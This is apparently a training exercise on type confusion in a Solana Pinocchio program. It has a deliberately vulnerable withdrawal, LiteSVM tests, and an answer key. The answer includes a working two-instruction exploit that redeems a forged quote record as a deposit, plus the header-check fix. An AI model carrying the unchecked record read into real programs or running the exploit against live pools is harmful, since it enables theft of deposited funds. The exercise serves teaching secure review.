# Problem 1317: Type Cosplay in a Pinocchio Program

- **Difficulty:** Hard
- **Topics:** Pinocchio, native program, account type discriminator, type cosplay, raw account data, exploit then fix, LiteSVM
- **Source:** Original. Read [`AccountView`](https://docs.rs/pinocchio/0.12.0/pinocchio/struct.AccountView.html)
  and [pinocchio-system `Transfer`](https://docs.rs/pinocchio-system/0.7.1/pinocchio_system/instructions/struct.Transfer.html).

## Real-world context

**From security reviews:** Neodyme's article on common Solana pitfalls has a section on account
confusion: a program that keeps several account types must check that each account it is given has
the type it expects, because an owner check alone does not tell the types apart
([Neodyme: Solana Common Pitfalls](https://neodyme.io/en/blog/solana_common_pitfalls)).

Anchor writes an eight-byte discriminator at the start of every account it creates and checks it
on every read, so the bug is rare in Anchor programs. A native or Pinocchio program reads bytes
straight out of the account, and nothing stops it from treating the bytes of one record type as
another when two types have the same layout. Reviewers of native programs, and of Pinocchio
programs written for speed, look for exactly this: a read of account data that is not preceded by
a type check.

## Problem

A pool program, written with [Pinocchio](https://docs.rs/pinocchio/0.12.0/pinocchio/), keeps its
lamports in a **pool** account that it owns. Users keep their claims in **records**: accounts of
exactly 48 bytes that the program owns and that the client creates before use (with the System
program, assigned to this program, all zero; the tests plant them with `put_account`).
A record has one layout for every kind of record:

```text
bytes  0..8   header   (reserved for a type marker)
bytes  8..40  key      (an address)
bytes 40..48  amount   (u64, little endian)
```

The instruction data starts with a one-byte tag. The accounts of each instruction are listed in
order:

- `Deposit(amount)` (tag 0): `[depositor (signer, writable), pool (writable), record (writable), system program]`.
  Moves `amount` lamports from the depositor to the pool with a System program transfer, and writes
  a **deposit record** into `record`: `key` is the depositor, `amount` is the amount, the header is `DEPOSIT_HEADER`.
- `RequestQuote(amount)` (tag 1): `[requester (signer), record (writable)]`. Writes a **quote
  record**: `key` is the requester, `amount` is any number they ask for, the header is `QUOTE_HEADER`.
  A quote is only a note for a later off-chain step; it moves no lamports and anyone can create one.
- `WithdrawLegacy` (tag 2, given, deployed today, **vulnerable**): `[owner (signer, writable), pool (writable), record (writable)]`.
  Reads `record`, requires that `key` is the signer, pays `amount` lamports from the pool to the
  signer and zeroes the record, which makes it available again.
- `Withdraw` (tag 3, the successor, **you fix it**): the same accounts and the same code as
  `WithdrawLegacy`.

Both writing instructions refuse a record that is not all zero (`Error::RecordInUse`, code 3).
The errors of the program are `Error::WrongAccountType` (1), `Error::NotYourRecord` (2) and
`Error::RecordInUse` (3), returned as custom errors.

The tests run real transactions in
[LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html) against your compiled program.
A Pinocchio crate has no client types, so the client side is given as plain data: a `Call` is the
account list and the data of one instruction, and the tests turn it into a real instruction.

**Part 1, exploit.** Write `exploit(target, view, loot)`. It returns the calls of one transaction
that the attacker signs. The attacker has never deposited anything. They have a wallet and a fresh,
all-zero record account that they own (`view.record`), and they want `loot` lamports out of the pool.
Part 1 runs against `Target::Legacy`. The helpers `deposit_call`, `request_quote_call` and
`withdraw_call` build the calls.

**Part 2, fix.** Fix the program so that the same exploit sent to `Target::Current` fails with
`Error::WrongAccountType` (1) and changes nothing, while an honest depositor can still withdraw
exactly what they deposited with `Withdraw`. Leave `WithdrawLegacy` as it is.

## Examples

```text
Alice deposits 3_000_000_000 lamports and Bob 2_000_000_000. The pool holds 5_000_000_000 above its
rent-exempt minimum. The attacker has deposited nothing.

exploit(Legacy, view, loot = 5_000_000_000), one transaction -> ok
    the attacker gains 5_000_000_000 lamports, the pool is left with its rent-exempt minimum
    Alice's and Bob's records still hold their amounts, but the pool cannot pay them

exploit(Current, view, 5_000_000_000) after the fix -> custom error 1 (WrongAccountType), nothing moves
Bob: Withdraw -> ok, Bob receives exactly 2_000_000_000 lamports
Mallory: Withdraw with Alice's deposit record -> custom error 2 (NotYourRecord)
```

## Constraints

- Part 1: the attacker's only signature is their own wallet and they never call `Deposit`.
- Part 2: change only what the markers of this file let you change in the starter; the record
  layout and the instruction tags stay as they are, and the headers must be eight bytes.

## Hints

1. `RequestQuote` and `Deposit` write records with the same layout. What tells `Withdraw` which
   one it was given? Look at the two headers in the starter.
2. A quote is written by the attacker, for any amount, and `WithdrawLegacy` only checks the
   signer against `key`. The attacker's address is in both.
3. The fix has two halves: the two kinds of record must start with different headers, and the
   reader must compare the header with the one it expects before it uses `key` and `amount`.

## Starter code

Write your code in [`anchor/practice/p1317_pinocchio_type_cosplay/src/lib.rs`](../anchor/practice/p1317_pinocchio_type_cosplay/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1317_pinocchio_type_cosplay/Cargo.toml
cargo test -p p1317_pinocchio_type_cosplay_practice
```

```rust
use pinocchio::{entrypoint, error::ProgramError, AccountView, Address, ProgramResult};
use pinocchio_system::instructions::Transfer;

solana_address::declare_id!("J1dQgimMrFtbykTUqQeDJR7U7fhr5xp5GWtD4apmmLSr");

entrypoint!(process);

pub const RECORD_LEN: usize = 48;
pub const HEADER_LEN: usize = 8;

pub const DEPOSIT: u8 = 0;
pub const REQUEST_QUOTE: u8 = 1;
pub const WITHDRAW_LEGACY: u8 = 2;
pub const WITHDRAW: u8 = 3;

/// The header that `Deposit` writes.
pub const DEPOSIT_HEADER: [u8; HEADER_LEN] = [0; HEADER_LEN];
/// The header that `RequestQuote` writes.
pub const QUOTE_HEADER: [u8; HEADER_LEN] = [0; HEADER_LEN];

#[repr(u32)]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Error {
    WrongAccountType = 1,
    NotYourRecord = 2,
    RecordInUse = 3,
}

impl From<Error> for ProgramError {
    fn from(error: Error) -> Self {
        ProgramError::Custom(error as u32)
    }
}

fn process(program_id: &Address, accounts: &mut [AccountView], data: &[u8]) -> ProgramResult {
    let (tag, rest) = data
        .split_first()
        .ok_or(ProgramError::InvalidInstructionData)?;
    match *tag {
        DEPOSIT => deposit(program_id, accounts, parse_amount(rest)?),
        REQUEST_QUOTE => request_quote(program_id, accounts, parse_amount(rest)?),
        WITHDRAW_LEGACY => withdraw_legacy(program_id, accounts),
        WITHDRAW => withdraw(program_id, accounts),
        _ => Err(ProgramError::InvalidInstructionData),
    }
}

fn parse_amount(bytes: &[u8]) -> Result<u64, ProgramError> {
    let bytes = bytes
        .try_into()
        .map_err(|_| ProgramError::InvalidInstructionData)?;
    Ok(u64::from_le_bytes(bytes))
}

fn deposit(program_id: &Address, accounts: &mut [AccountView], amount: u64) -> ProgramResult {
    let [depositor, pool, record, _system_program] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    check_pool(program_id, pool)?;
    check_signer(depositor)?;
    write_record(
        program_id,
        record,
        DEPOSIT_HEADER,
        depositor.address(),
        amount,
    )?;
    Transfer {
        from: depositor,
        to: pool,
        lamports: amount,
    }
    .invoke()
}

fn request_quote(program_id: &Address, accounts: &mut [AccountView], amount: u64) -> ProgramResult {
    let [requester, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    check_signer(requester)?;
    write_record(
        program_id,
        record,
        QUOTE_HEADER,
        requester.address(),
        amount,
    )
}

/// The deployed version. Vulnerable: do not edit.
fn withdraw_legacy(program_id: &Address, accounts: &mut [AccountView]) -> ProgramResult {
    let [owner, pool, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let entry = Record::read(program_id, record)?;
    pay_out(program_id, owner, pool, record, &entry)
}

/// The successor of `withdraw_legacy`: fix it.
fn withdraw(program_id: &Address, accounts: &mut [AccountView]) -> ProgramResult {
    let [owner, pool, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let entry = Record::read(program_id, record)?;
    pay_out(program_id, owner, pool, record, &entry)
}

/// The content of a record.
struct Record {
    header: [u8; HEADER_LEN],
    key: Address,
    amount: u64,
}

impl Record {
    /// Reads `account`, which must be owned by this program and have the size of a record.
    fn read(program_id: &Address, account: &AccountView) -> Result<Record, ProgramError> {
        if !account.owned_by(program_id) {
            return Err(ProgramError::IncorrectProgramId);
        }
        let data = account.try_borrow()?;
        let bytes = <[u8; RECORD_LEN]>::try_from(&data[..])
            .map_err(|_| ProgramError::InvalidAccountData)?;
        let mut header = [0; HEADER_LEN];
        header.copy_from_slice(&bytes[..HEADER_LEN]);
        let mut key = [0; 32];
        key.copy_from_slice(&bytes[HEADER_LEN..HEADER_LEN + 32]);
        let mut amount = [0; 8];
        amount.copy_from_slice(&bytes[HEADER_LEN + 32..]);
        Ok(Record {
            header,
            key: Address::new_from_array(key),
            amount: u64::from_le_bytes(amount),
        })
    }
}

/// Writes a record into `account`, which must be owned by this program and all zero.
fn write_record(
    program_id: &Address,
    account: &mut AccountView,
    header: [u8; HEADER_LEN],
    key: &Address,
    amount: u64,
) -> ProgramResult {
    if !account.owned_by(program_id) {
        return Err(ProgramError::IncorrectProgramId);
    }
    let mut data = account.try_borrow_mut()?;
    if data.len() != RECORD_LEN {
        return Err(ProgramError::InvalidAccountData);
    }
    if data.iter().any(|byte| *byte != 0) {
        return Err(Error::RecordInUse.into());
    }
    data[..HEADER_LEN].copy_from_slice(&header);
    data[HEADER_LEN..HEADER_LEN + 32].copy_from_slice(key.as_array());
    data[HEADER_LEN + 32..].copy_from_slice(&amount.to_le_bytes());
    Ok(())
}

/// Pays the amount of `entry` from the pool to `owner` and zeroes the record.
fn pay_out(
    program_id: &Address,
    owner: &mut AccountView,
    pool: &mut AccountView,
    record: &mut AccountView,
    entry: &Record,
) -> ProgramResult {
    check_pool(program_id, pool)?;
    check_signer(owner)?;
    if owner.address() != &entry.key {
        return Err(Error::NotYourRecord.into());
    }
    let pool_left = pool
        .lamports()
        .checked_sub(entry.amount)
        .ok_or(ProgramError::InsufficientFunds)?;
    let owner_total = owner
        .lamports()
        .checked_add(entry.amount)
        .ok_or(ProgramError::ArithmeticOverflow)?;
    pool.set_lamports(pool_left);
    owner.set_lamports(owner_total);
    record.try_borrow_mut()?.fill(0);
    Ok(())
}

fn check_pool(program_id: &Address, pool: &AccountView) -> ProgramResult {
    if pool.owned_by(program_id) {
        Ok(())
    } else {
        Err(ProgramError::IncorrectProgramId)
    }
}

fn check_signer(account: &AccountView) -> ProgramResult {
    if account.is_signer() {
        Ok(())
    } else {
        Err(ProgramError::MissingRequiredSignature)
    }
}

/// One account of an instruction.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Debug)]
pub struct Meta {
    pub address: Address,
    pub is_signer: bool,
    pub is_writable: bool,
}

/// One instruction of a transaction: its accounts and its data.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Debug)]
pub struct Call {
    pub accounts: Vec<Meta>,
    pub data: Vec<u8>,
}

/// Which withdrawal a call goes to.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `WithdrawLegacy`, the deployed version.
    Legacy,
    /// `Withdraw`, the version you fix.
    Current,
}

/// What an attacker knows before attacking.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub attacker: Address,
    /// A fresh, all-zero record account owned by the program.
    pub record: Address,
    /// The pool account.
    pub pool: Address,
}

#[cfg(not(target_os = "solana"))]
fn meta(address: Address, is_signer: bool, is_writable: bool) -> Meta {
    Meta {
        address,
        is_signer,
        is_writable,
    }
}

#[cfg(not(target_os = "solana"))]
fn amount_data(tag: u8, amount: u64) -> Vec<u8> {
    let mut data = vec![tag];
    data.extend_from_slice(&amount.to_le_bytes());
    data
}

/// `depositor` deposits `amount` lamports into `pool` and gets a deposit record in `record`.
#[cfg(not(target_os = "solana"))]
pub fn deposit_call(depositor: Address, pool: Address, record: Address, amount: u64) -> Call {
    let system_program = Address::new_from_array([0; 32]);
    Call {
        accounts: vec![
            meta(depositor, true, true),
            meta(pool, false, true),
            meta(record, false, true),
            meta(system_program, false, false),
        ],
        data: amount_data(DEPOSIT, amount),
    }
}

/// `requester` writes a quote of `amount` into `record`.
#[cfg(not(target_os = "solana"))]
pub fn request_quote_call(requester: Address, record: Address, amount: u64) -> Call {
    Call {
        accounts: vec![meta(requester, true, false), meta(record, false, true)],
        data: amount_data(REQUEST_QUOTE, amount),
    }
}

/// `owner` redeems `record` against `pool`.
#[cfg(not(target_os = "solana"))]
pub fn withdraw_call(target: Target, owner: Address, pool: Address, record: Address) -> Call {
    let tag = match target {
        Target::Legacy => WITHDRAW_LEGACY,
        Target::Current => WITHDRAW,
    };
    Call {
        accounts: vec![
            meta(owner, true, true),
            meta(pool, false, true),
            meta(record, false, true),
        ],
        data: vec![tag],
    }
}

/// Part 1. The calls of one transaction, signed by `view.attacker`, that take `loot` lamports out of
/// the pool without a deposit.
#[cfg(not(target_os = "solana"))]
pub fn exploit(target: Target, view: &AttackerView, loot: u64) -> Vec<Call> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use test_utils::*;

    const SOL: u64 = 1_000_000_000;

    struct Fixture {
        svm: LiteSVM,
        payer: Keypair,
        pool: Pubkey,
    }

    fn pubkey(address: &Address) -> Pubkey {
        Pubkey::new_from_array(address.to_bytes())
    }

    fn address(key: &Pubkey) -> Address {
        Address::new_from_array(key.to_bytes())
    }

    fn program_id() -> Pubkey {
        pubkey(&ID)
    }

    fn to_instruction(call: &Call) -> Instruction {
        let accounts = call
            .accounts
            .iter()
            .map(|m| AccountMeta {
                pubkey: pubkey(&m.address),
                is_signer: m.is_signer,
                is_writable: m.is_writable,
            })
            .collect();
        Instruction {
            program_id: program_id(),
            accounts,
            data: call.data.clone(),
        }
    }

    fn fixture() -> Fixture {
        let (mut svm, payer) = test_utils::setup!(program_id());
        let pool = Pubkey::new_unique();
        put_account(&mut svm, pool, program_id(), Vec::new());
        Fixture { svm, payer, pool }
    }

    /// An all-zero record account owned by the program, like the client creates it.
    fn new_record(f: &mut Fixture) -> Pubkey {
        let record = Pubkey::new_unique();
        put_account(&mut f.svm, record, program_id(), vec![0; RECORD_LEN]);
        record
    }

    fn run(f: &mut Fixture, calls: &[Call], signers: &[&Keypair]) -> TransactionResult {
        let ixs: Vec<Instruction> = calls.iter().map(to_instruction).collect();
        send(&mut f.svm, &f.payer, &ixs, signers)
    }

    /// `wallet` deposits `amount` and returns its deposit record.
    fn deposit(f: &mut Fixture, wallet: &Keypair, amount: u64) -> Pubkey {
        let record = new_record(f);
        let call = deposit_call(
            address(&wallet.pubkey()),
            address(&f.pool),
            address(&record),
            amount,
        );
        run(f, &[call], &[wallet]).expect("deposit");
        record
    }

    fn lamports(f: &Fixture, key: &Pubkey) -> u64 {
        f.svm.get_balance(key).unwrap_or(0)
    }

    fn pool_spare(f: &Fixture) -> u64 {
        lamports(f, &f.pool) - f.svm.minimum_balance_for_rent_exemption(0)
    }

    fn record_data(f: &Fixture, record: &Pubkey) -> Vec<u8> {
        f.svm.get_account(record).expect("record").data
    }

    fn view(f: &Fixture, attacker: &Keypair, record: &Pubkey) -> AttackerView {
        AttackerView {
            attacker: address(&attacker.pubkey()),
            record: address(record),
            pool: address(&f.pool),
        }
    }

    fn attack(
        f: &mut Fixture,
        target: Target,
        attacker: &Keypair,
        record: &Pubkey,
        loot: u64,
    ) -> TransactionResult {
        let calls = exploit(target, &view(f, attacker, record), loot);
        assert!(
            calls.iter().all(|call| call.data.first() != Some(&DEPOSIT)),
            "the attacker never deposits"
        );
        run(f, &calls, &[attacker])
    }

    #[test]
    fn exploit_drains_the_pool_with_a_quote() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let bob = funded_keypair(&mut f.svm, 10 * SOL);
        let attacker = funded_keypair(&mut f.svm, SOL);
        let alice_record = deposit(&mut f, &alice, 3 * SOL);
        deposit(&mut f, &bob, 2 * SOL);
        assert_eq!(pool_spare(&f), 5 * SOL);
        let record = new_record(&mut f);
        attack(&mut f, Target::Legacy, &attacker, &record, 5 * SOL).expect("the exploit succeeds");
        assert_eq!(lamports(&f, &attacker.pubkey()), 6 * SOL);
        assert_eq!(pool_spare(&f), 0);
        let claim = withdraw_call(
            Target::Legacy,
            address(&alice.pubkey()),
            address(&f.pool),
            address(&alice_record),
        );
        let result = run(&mut f, &[claim], &[&alice]);
        assert_eq!(
            instruction_error(&result),
            Some(InstructionError::InsufficientFunds),
            "the pool cannot pay Alice any more"
        );
        assert_eq!(
            record_data(&f, &record),
            vec![0; RECORD_LEN],
            "the record is reusable"
        );
    }

    #[test]
    fn exploit_takes_exactly_the_quoted_amount() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let attacker = funded_keypair(&mut f.svm, SOL);
        deposit(&mut f, &alice, 3 * SOL);
        for loot in [1, 1_234_567_890] {
            let before = lamports(&f, &attacker.pubkey());
            let spare = pool_spare(&f);
            let record = new_record(&mut f);
            attack(&mut f, Target::Legacy, &attacker, &record, loot).expect("the exploit succeeds");
            assert_eq!(
                lamports(&f, &attacker.pubkey()),
                before + loot,
                "loot {loot}"
            );
            assert_eq!(pool_spare(&f), spare - loot, "loot {loot}");
        }
    }

    #[test]
    fn exploit_cannot_take_more_than_the_pool_holds() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let attacker = funded_keypair(&mut f.svm, SOL);
        deposit(&mut f, &alice, 3 * SOL);
        let record = new_record(&mut f);
        let everything = lamports(&f, &f.pool);
        let result = attack(&mut f, Target::Legacy, &attacker, &record, everything + 1);
        assert_eq!(
            instruction_error(&result),
            Some(InstructionError::InsufficientFunds)
        );
        assert_eq!(pool_spare(&f), 3 * SOL);
    }

    #[test]
    fn current_withdraw_rejects_a_quote_record() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let attacker = funded_keypair(&mut f.svm, SOL);
        deposit(&mut f, &alice, 3 * SOL);
        for loot in [1, 3 * SOL] {
            let record = new_record(&mut f);
            let result = attack(&mut f, Target::Current, &attacker, &record, loot);
            assert_eq!(
                custom_error(&result),
                Some(Error::WrongAccountType as u32),
                "loot {loot}"
            );
            assert_eq!(
                record_data(&f, &record),
                vec![0; RECORD_LEN],
                "the quote was rolled back"
            );
        }
        assert_eq!(pool_spare(&f), 3 * SOL);
        assert_eq!(lamports(&f, &attacker.pubkey()), SOL);
    }

    #[test]
    fn deposit_and_quote_records_start_with_different_headers() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let deposit_record = deposit(&mut f, &alice, SOL);
        let quote_record = new_record(&mut f);
        let call = request_quote_call(address(&alice.pubkey()), address(&quote_record), SOL);
        run(&mut f, &[call], &[&alice]).expect("request a quote");
        let deposit_data = record_data(&f, &deposit_record);
        let quote_data = record_data(&f, &quote_record);
        assert_eq!(
            deposit_data[HEADER_LEN..],
            quote_data[HEADER_LEN..],
            "same key and amount"
        );
        assert_ne!(deposit_data[..HEADER_LEN], quote_data[..HEADER_LEN]);
    }

    #[test]
    fn honest_withdrawals_still_work_after_the_fix() {
        let mut f = fixture();
        let alice = funded_keypair(&mut f.svm, 10 * SOL);
        let bob = funded_keypair(&mut f.svm, 10 * SOL);
        let mallory = funded_keypair(&mut f.svm, SOL);
        let alice_record = deposit(&mut f, &alice, 3 * SOL);
        let bob_record = deposit(&mut f, &bob, 2 * SOL);
        let scratch = new_record(&mut f);
        let result = attack(&mut f, Target::Current, &mallory, &scratch, 5 * SOL);
        assert_eq!(custom_error(&result), Some(Error::WrongAccountType as u32));
        let theft = withdraw_call(
            Target::Current,
            address(&mallory.pubkey()),
            address(&f.pool),
            address(&alice_record),
        );
        let result = run(&mut f, &[theft], &[&mallory]);
        assert_eq!(custom_error(&result), Some(Error::NotYourRecord as u32));
        let call = withdraw_call(
            Target::Current,
            address(&bob.pubkey()),
            address(&f.pool),
            address(&bob_record),
        );
        run(&mut f, &[call], &[&bob]).expect("Bob withdraws");
        assert_eq!(lamports(&f, &bob.pubkey()), 10 * SOL);
        assert_eq!(pool_spare(&f), 3 * SOL);
        assert_eq!(record_data(&f, &bob_record), vec![0; RECORD_LEN]);
        assert_eq!(lamports(&f, &mallory.pubkey()), SOL);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** Both record types have the same layout and the starter writes the same header (all zero)
for both, so a record says nothing about the instruction that made it. `RequestQuote` lets the
attacker write a record of their own with any amount, and `WithdrawLegacy` treats every record it
owns as a deposit, so the attacker "redeems" a deposit that never happened. The exploit is the two
instructions in one transaction: `RequestQuote(loot)` on the attacker's record, then
`WithdrawLegacy` with the same record.

The fix is what Anchor does for every account: give each type its own marker and check it before
trusting the rest. The two header constants become different eight-byte values, and `Withdraw`
compares the header of the record with `DEPOSIT_HEADER` and returns `WrongAccountType` when it is
not equal, before anything is paid.

**Rust concepts:** raw byte layouts with `copy_from_slice` and `u64::from_le_bytes`, `let ... else`
for account lists, `?` on `ProgramError`, `#[repr(u32)]` enums as custom errors, `cfg(not(target_os = "solana"))`
for client helpers.

```rust
use pinocchio::{entrypoint, error::ProgramError, AccountView, Address, ProgramResult};
use pinocchio_system::instructions::Transfer;

solana_address::declare_id!("J1dQgimMrFtbykTUqQeDJR7U7fhr5xp5GWtD4apmmLSr");

entrypoint!(process);

pub const RECORD_LEN: usize = 48;
pub const HEADER_LEN: usize = 8;

pub const DEPOSIT: u8 = 0;
pub const REQUEST_QUOTE: u8 = 1;
pub const WITHDRAW_LEGACY: u8 = 2;
pub const WITHDRAW: u8 = 3;

/// The header that `Deposit` writes.
pub const DEPOSIT_HEADER: [u8; HEADER_LEN] = *b"DEPOSIT\0";
/// The header that `RequestQuote` writes.
pub const QUOTE_HEADER: [u8; HEADER_LEN] = *b"QUOTE\0\0\0";

#[repr(u32)]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Error {
    WrongAccountType = 1,
    NotYourRecord = 2,
    RecordInUse = 3,
}

impl From<Error> for ProgramError {
    fn from(error: Error) -> Self {
        ProgramError::Custom(error as u32)
    }
}

fn process(program_id: &Address, accounts: &mut [AccountView], data: &[u8]) -> ProgramResult {
    let (tag, rest) = data
        .split_first()
        .ok_or(ProgramError::InvalidInstructionData)?;
    match *tag {
        DEPOSIT => deposit(program_id, accounts, parse_amount(rest)?),
        REQUEST_QUOTE => request_quote(program_id, accounts, parse_amount(rest)?),
        WITHDRAW_LEGACY => withdraw_legacy(program_id, accounts),
        WITHDRAW => withdraw(program_id, accounts),
        _ => Err(ProgramError::InvalidInstructionData),
    }
}

fn parse_amount(bytes: &[u8]) -> Result<u64, ProgramError> {
    let bytes = bytes
        .try_into()
        .map_err(|_| ProgramError::InvalidInstructionData)?;
    Ok(u64::from_le_bytes(bytes))
}

fn deposit(program_id: &Address, accounts: &mut [AccountView], amount: u64) -> ProgramResult {
    let [depositor, pool, record, _system_program] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    check_pool(program_id, pool)?;
    check_signer(depositor)?;
    write_record(
        program_id,
        record,
        DEPOSIT_HEADER,
        depositor.address(),
        amount,
    )?;
    Transfer {
        from: depositor,
        to: pool,
        lamports: amount,
    }
    .invoke()
}

fn request_quote(program_id: &Address, accounts: &mut [AccountView], amount: u64) -> ProgramResult {
    let [requester, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    check_signer(requester)?;
    write_record(
        program_id,
        record,
        QUOTE_HEADER,
        requester.address(),
        amount,
    )
}

/// The deployed version. Vulnerable: do not edit.
fn withdraw_legacy(program_id: &Address, accounts: &mut [AccountView]) -> ProgramResult {
    let [owner, pool, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let entry = Record::read(program_id, record)?;
    pay_out(program_id, owner, pool, record, &entry)
}

/// The successor of `withdraw_legacy`: fix it.
fn withdraw(program_id: &Address, accounts: &mut [AccountView]) -> ProgramResult {
    let [owner, pool, record] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    let entry = Record::read(program_id, record)?;
    if entry.header != DEPOSIT_HEADER {
        return Err(Error::WrongAccountType.into());
    }
    pay_out(program_id, owner, pool, record, &entry)
}

/// The content of a record.
struct Record {
    header: [u8; HEADER_LEN],
    key: Address,
    amount: u64,
}

impl Record {
    /// Reads `account`, which must be owned by this program and have the size of a record.
    fn read(program_id: &Address, account: &AccountView) -> Result<Record, ProgramError> {
        if !account.owned_by(program_id) {
            return Err(ProgramError::IncorrectProgramId);
        }
        let data = account.try_borrow()?;
        let bytes = <[u8; RECORD_LEN]>::try_from(&data[..])
            .map_err(|_| ProgramError::InvalidAccountData)?;
        let mut header = [0; HEADER_LEN];
        header.copy_from_slice(&bytes[..HEADER_LEN]);
        let mut key = [0; 32];
        key.copy_from_slice(&bytes[HEADER_LEN..HEADER_LEN + 32]);
        let mut amount = [0; 8];
        amount.copy_from_slice(&bytes[HEADER_LEN + 32..]);
        Ok(Record {
            header,
            key: Address::new_from_array(key),
            amount: u64::from_le_bytes(amount),
        })
    }
}

/// Writes a record into `account`, which must be owned by this program and all zero.
fn write_record(
    program_id: &Address,
    account: &mut AccountView,
    header: [u8; HEADER_LEN],
    key: &Address,
    amount: u64,
) -> ProgramResult {
    if !account.owned_by(program_id) {
        return Err(ProgramError::IncorrectProgramId);
    }
    let mut data = account.try_borrow_mut()?;
    if data.len() != RECORD_LEN {
        return Err(ProgramError::InvalidAccountData);
    }
    if data.iter().any(|byte| *byte != 0) {
        return Err(Error::RecordInUse.into());
    }
    data[..HEADER_LEN].copy_from_slice(&header);
    data[HEADER_LEN..HEADER_LEN + 32].copy_from_slice(key.as_array());
    data[HEADER_LEN + 32..].copy_from_slice(&amount.to_le_bytes());
    Ok(())
}

/// Pays the amount of `entry` from the pool to `owner` and zeroes the record.
fn pay_out(
    program_id: &Address,
    owner: &mut AccountView,
    pool: &mut AccountView,
    record: &mut AccountView,
    entry: &Record,
) -> ProgramResult {
    check_pool(program_id, pool)?;
    check_signer(owner)?;
    if owner.address() != &entry.key {
        return Err(Error::NotYourRecord.into());
    }
    let pool_left = pool
        .lamports()
        .checked_sub(entry.amount)
        .ok_or(ProgramError::InsufficientFunds)?;
    let owner_total = owner
        .lamports()
        .checked_add(entry.amount)
        .ok_or(ProgramError::ArithmeticOverflow)?;
    pool.set_lamports(pool_left);
    owner.set_lamports(owner_total);
    record.try_borrow_mut()?.fill(0);
    Ok(())
}

fn check_pool(program_id: &Address, pool: &AccountView) -> ProgramResult {
    if pool.owned_by(program_id) {
        Ok(())
    } else {
        Err(ProgramError::IncorrectProgramId)
    }
}

fn check_signer(account: &AccountView) -> ProgramResult {
    if account.is_signer() {
        Ok(())
    } else {
        Err(ProgramError::MissingRequiredSignature)
    }
}

/// One account of an instruction.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Debug)]
pub struct Meta {
    pub address: Address,
    pub is_signer: bool,
    pub is_writable: bool,
}

/// One instruction of a transaction: its accounts and its data.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Debug)]
pub struct Call {
    pub accounts: Vec<Meta>,
    pub data: Vec<u8>,
}

/// Which withdrawal a call goes to.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `WithdrawLegacy`, the deployed version.
    Legacy,
    /// `Withdraw`, the version you fix.
    Current,
}

/// What an attacker knows before attacking.
#[cfg(not(target_os = "solana"))]
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub attacker: Address,
    /// A fresh, all-zero record account owned by the program.
    pub record: Address,
    /// The pool account.
    pub pool: Address,
}

#[cfg(not(target_os = "solana"))]
fn meta(address: Address, is_signer: bool, is_writable: bool) -> Meta {
    Meta {
        address,
        is_signer,
        is_writable,
    }
}

#[cfg(not(target_os = "solana"))]
fn amount_data(tag: u8, amount: u64) -> Vec<u8> {
    let mut data = vec![tag];
    data.extend_from_slice(&amount.to_le_bytes());
    data
}

/// `depositor` deposits `amount` lamports into `pool` and gets a deposit record in `record`.
#[cfg(not(target_os = "solana"))]
pub fn deposit_call(depositor: Address, pool: Address, record: Address, amount: u64) -> Call {
    let system_program = Address::new_from_array([0; 32]);
    Call {
        accounts: vec![
            meta(depositor, true, true),
            meta(pool, false, true),
            meta(record, false, true),
            meta(system_program, false, false),
        ],
        data: amount_data(DEPOSIT, amount),
    }
}

/// `requester` writes a quote of `amount` into `record`.
#[cfg(not(target_os = "solana"))]
pub fn request_quote_call(requester: Address, record: Address, amount: u64) -> Call {
    Call {
        accounts: vec![meta(requester, true, false), meta(record, false, true)],
        data: amount_data(REQUEST_QUOTE, amount),
    }
}

/// `owner` redeems `record` against `pool`.
#[cfg(not(target_os = "solana"))]
pub fn withdraw_call(target: Target, owner: Address, pool: Address, record: Address) -> Call {
    let tag = match target {
        Target::Legacy => WITHDRAW_LEGACY,
        Target::Current => WITHDRAW,
    };
    Call {
        accounts: vec![
            meta(owner, true, true),
            meta(pool, false, true),
            meta(record, false, true),
        ],
        data: vec![tag],
    }
}

/// Part 1. The calls of one transaction, signed by `view.attacker`, that take `loot` lamports out of
/// the pool without a deposit.
#[cfg(not(target_os = "solana"))]
pub fn exploit(target: Target, view: &AttackerView, loot: u64) -> Vec<Call> {
    vec![
        request_quote_call(view.attacker, view.record, loot),
        withdraw_call(target, view.attacker, view.pool, view.record),
    ]
}
```

Full tested solution: [`anchor/solutions/p1317_pinocchio_type_cosplay/src/lib.rs`](../anchor/solutions/p1317_pinocchio_type_cosplay/src/lib.rs)

</details>
